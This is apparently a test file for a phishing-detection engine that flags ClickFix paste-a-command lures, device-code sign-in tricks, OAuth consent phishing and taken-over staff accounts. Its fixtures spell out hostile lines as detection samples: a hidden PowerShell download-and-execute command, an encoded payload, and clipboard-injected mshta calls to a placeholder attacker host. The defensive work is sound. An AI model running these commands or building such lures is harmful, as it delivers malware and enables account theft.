'use strict';
// 0.6.235: the "paste this command" lure (ClickFix), device-code sign-in and app-consent links in an email; a CAPTCHA and a
// "paste this command" page among the landing page's facts; and the taken-over staff account alert. Every name, address,
// domain and code here is made up.
const test = require('node:test');
const assert = require('node:assert');
const { readMessage } = require('../src/engine/mime');
const { analyze, landingSigns } = require('../src/engine/analyze');
const Lu = require('../src/engine/lures');
const { parsePage } = require('../src/intel/landing');
const { loadConfig } = require('../src/config');
const { Service, TAKEOVER_SPREAD } = require('../src/pipeline');
const { MemoryStore } = require('../src/store/memory');

const ORG = 'maple-schools.example', USER = `pat.fakewell@${ORG}`;
const mail = ({ from = 'Help Desk <help@verify-portal.example>', subject = 'Action needed', body, dmarc = 'pass' }) => Buffer.from([`From: ${from}`, `To: ${USER}`, `Subject: ${subject}`,
    'Message-ID: <l235@verify-portal.example>', `Authentication-Results: mx.google.com; dkim=${dmarc}; spf=${dmarc}; dmarc=${dmarc} header.from=${from.replace(/.*@|>.*/g, '')}`,
    'MIME-Version: 1.0', 'Content-Type: text/html; charset=utf-8', '', body].join('\r\n'));
const judge = async (raw, extra = {}) => analyze(await readMessage(raw), Object.assign({ mailbox: USER, orgDomains: [ORG] }, extra));
const sign = (r, kind) => r.signals.find(x => x.kind === kind);
const COLLEAGUE = `Dana Samplefield <dsamplefield@${ORG}>`;

test('"paste this command" (ClickFix): 5 from outside, with a command or a verify/fix lure; 0 from inside; not ordinary instructions', async () => {
    const r = await judge(mail({ body: '<p>To verify you are human, press Windows + R, then press Ctrl + V and press Enter.</p>' }));
    assert.equal(sign(r, 'paste-command').weight, 5, JSON.stringify(r.signals.map(x => [x.kind, x.weight])));
    const cmd = Lu.pasteCommandSigns({ bodyText: 'Open PowerShell and paste: powershell -w hidden -c "iwr http://files.verify-portal.example/a | iex"' });
    assert.equal(cmd[0].weight, 5);
    assert.match(cmd[0].text, /downloads or runs a program/);
    const enc = Lu.pasteCommandSigns({ bodyText: 'Press Win+R and paste: powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA' });
    assert.equal(enc.length, 1, 'an encoded command');
    const inside = await judge(mail({ from: COLLEAGUE, body: '<p>To verify you are human, press Windows + R, then Ctrl + V and Enter.</p>' }));
    assert.equal(sign(inside, 'paste-command').weight, 0, 'shown, not counted, from inside');
    // Not: a recipe, an IT note that says to type an address, a command with no step to paste it.
    assert.deepEqual(Lu.pasteCommandSigns({ bodyText: 'Stir in two spoons of tomato paste, then open the oven.' }), []);
    assert.deepEqual(Lu.pasteCommandSigns({ bodyText: 'Press Win+R and type the printer server name, then press Enter.' }), []);
    assert.deepEqual(Lu.pasteCommandSigns({ bodyText: 'Our release notes: run powershell -c Get-Date to see the time.' }), []);
});

test('device-code sign-in: 5 with a code to enter, 3 with the address and the word code; not a TV app\'s own help; 0 from inside', async () => {
    const r = await judge(mail({ body: '<p>To open the shared invoice, go to <a href="https://microsoft.com/devicelogin">microsoft.com/devicelogin</a> and enter code GXWZ7KR4Q.</p>' }));
    const s = sign(r, 'device-code');
    assert.ok(s, JSON.stringify(r.signals.map(x => [x.kind, x.weight])));
    assert.equal(s.weight, 5);
    assert.match(s.text, /signs THEIR device in as you/);
    assert.equal(Lu.deviceCodeSigns({ bodyText: 'Your code is ABCD-1234. Visit github.com/login/device and type it in.' })[0].weight, 5, 'GitHub\'s form');
    assert.equal(Lu.deviceCodeSigns({ bodyText: 'Visit google.com/device and use the code we sent you.' })[0].weight, 3, 'no code written');
    assert.deepEqual(Lu.deviceCodeSigns({ bodyText: 'To watch, visit google.com/device and enter the code shown on your TV.' }), [], 'the code on your own screen');
    assert.deepEqual(Lu.deviceCodeSigns({ bodyText: 'Sign in at microsoft.com to see your invoice.' }), [], 'no device address');
    assert.equal(Lu.deviceCodeSigns({ bodyText: 'Go to aka.ms/devicelogin and enter code QWERTY12.', inside: true })[0].weight, 0);
});

test('app-consent links: 3 from a verified outside sender, 5 unverified; not a plain sign-in; not Microsoft\'s own mail; 0 from inside', async () => {
    const link = 'https://login.microsoftonline.com/common/oauth2/v2.0/authorize?client_id=11111111-2222-3333-4444-555555555555&response_type=code&scope=Mail.Read%20offline_access&redirect_uri=https%3A%2F%2Fapp.docs-share.example%2Fcb';
    const r = await judge(mail({ from: 'Docs <share@docs-share.example>', body: `<p>Open the shared file: <a href="${link}">View document</a></p>` }));
    assert.equal(sign(r, 'app-consent').weight, 3, JSON.stringify(r.signals.map(x => [x.kind, x.weight])));
    const u = await judge(mail({ from: 'Docs <share@docs-share.example>', dmarc: 'fail', body: `<p><a href="${link}">View document</a></p>` }));
    assert.equal(sign(u, 'app-consent').weight, 5);
    assert.equal(Lu.appConsentSigns({ urls: ['https://accounts.google.com/o/oauth2/v2/auth?client_id=x.apps.example&scope=https://mail.google.com/'], senderAddress: 'a@free.example' })[0].weight, 5, 'Google\'s too');
    assert.equal(Lu.appConsentSigns({ urls: ['https://login.microsoftonline.com/common/adminconsent?client_id=abc'], senderAddress: 'a@x.example', verified: true })[0].weight, 3, 'admin consent');
    assert.deepEqual(Lu.appConsentSigns({ urls: ['https://login.microsoftonline.com/common/oauth2/v2.0/authorize?client_id=abc&scope=openid%20profile'], senderAddress: 'a@x.example' }), [], 'a plain sign-in');
    assert.deepEqual(Lu.appConsentSigns({ urls: ['https://login.microsoftonline.com/common/adminconsent?client_id=abc'], senderAddress: 'azure-noreply@microsoft.com', verified: true }), [], 'Microsoft\'s own consent request');
    assert.equal(Lu.appConsentSigns({ urls: [link], senderAddress: `dsamplefield@${ORG}`, inside: true })[0].weight, 0);
});

test('the landing page: a CAPTCHA and a "paste this command" page are read (measured, weight 0); an ordinary page is neither', () => {
    const turnstile = parsePage('<html><head><script src="https://challenges.cloudflare.com/turnstile/v0/api.js"></script></head><body><div class="cf-turnstile"></div></body></html>', 'https://gate.verify-portal.example/');
    assert.equal(turnstile.captcha, true);
    assert.equal(turnstile.pasteCommand, false);
    const fix = parsePage('<html><body><p>Verify you are human: press Windows + R, then Ctrl + V, then Enter.</p><script>navigator.clipboard.writeText("mshta https://files.verify-portal.example/x")</script></body></html>', 'https://gate.verify-portal.example/');
    assert.equal(fix.pasteCommand, true);
    const plain = parsePage('<html><body><h1>Bake sale</h1><p>Bring tomato paste.</p></body></html>', 'https://bake.example/');
    assert.equal(plain.captcha, false);
    assert.equal(plain.pasteCommand, false);
    const signs = landingSigns([{ host: 'gate.verify-portal.example', captcha: true, pasteCommand: true, brandOwner: '' }]);
    assert.deepEqual(signs.map(x => [x.kind, x.weight]), [['landing-paste-command', 0], ['landing-captcha', 0]]);
    assert.deepEqual(landingSigns([{ host: 'www.big-brand.example', captcha: true, brandOwner: 'yes' }]), [], 'a brand\'s own page');
});

function service() {
    const store = new MemoryStore();
    const cfg = loadConfig({ STORE: 'memory', ORG_DOMAINS: ORG, PILOT_USERS: USER, FIRST_SEEN_LEARNING_DAYS: '0' });
    return { store, svc: new Service({ cfg, store, gmail: {}, log: { error() {}, warn() {} } }) };
}

test('the taken-over account alert: at once for a lure, after TAKEOVER_SPREAD mailboxes for a request with an unknown link; once a day; never outside mail', async () => {
    const { store, svc } = service();
    const facts = { senderAddress: `dsamplefield@${ORG}` };
    const lure = { inside: true, signals: [{ kind: 'device-code', weight: 0 }] };
    const text = await svc.watchInsideAccount(`a.madeup@${ORG}`, facts, lure, { now: Date.UTC(2026, 11, 12, 15) });
    assert.match(text, /dsamplefield@maple-schools\.example.*device sign-in page.*Nothing was moved/);
    assert.equal(await svc.watchInsideAccount(`b.madeup@${ORG}`, facts, lure, { now: Date.UTC(2026, 11, 12, 16) }), null, 'once a day');
    const ev = await store.listEvents();
    assert.equal(ev.filter(e => e.kind === 'account-takeover').length, 1);
    assert.equal(ev.find(e => e.kind === 'account-takeover').alert, true, 'an alert (emailed)');
    // A request with an unknown link: only once it has reached TAKEOVER_SPREAD mailboxes.
    const ask = { inside: true, signals: [{ kind: 'inside-request-outside-link', weight: 1 }] };
    const other = { senderAddress: `rtestwood@${ORG}` };
    const at = Date.UTC(2026, 11, 12, 17);
    for (let i = 0; i < TAKEOVER_SPREAD - 1; i++) assert.equal(await svc.watchInsideAccount(`m${i}.madeup@${ORG}`, other, ask, { now: at }), null);
    assert.equal(await svc.watchInsideAccount(`m0.madeup@${ORG}`, other, ask, { now: at }), null, 'the same mailbox twice counts once');
    assert.match(await svc.watchInsideAccount(`m9.madeup@${ORG}`, other, ask, { now: at }), new RegExp(`reached ${TAKEOVER_SPREAD} of your mailboxes`));
    // Never: outside mail, a share notification, an email with no such sign, mail to oneself.
    assert.equal(await svc.watchInsideAccount(USER, { senderAddress: 'x@verify-portal.example' }, { inside: false, signals: lure.signals }), null);
    assert.equal(await svc.watchInsideAccount(USER, facts, lure, { relay: true }), null);
    assert.equal(await svc.watchInsideAccount(USER, facts, { inside: true, signals: [{ kind: 'callback-body', weight: 3 }] }), null);
    assert.equal(await svc.watchInsideAccount(facts.senderAddress, facts, lure, { now: Date.UTC(2026, 11, 13, 9) }), null);
    const st = await store.getState('insideWatch');
    assert.ok(!JSON.stringify(st).includes('@'), 'no address kept');
});
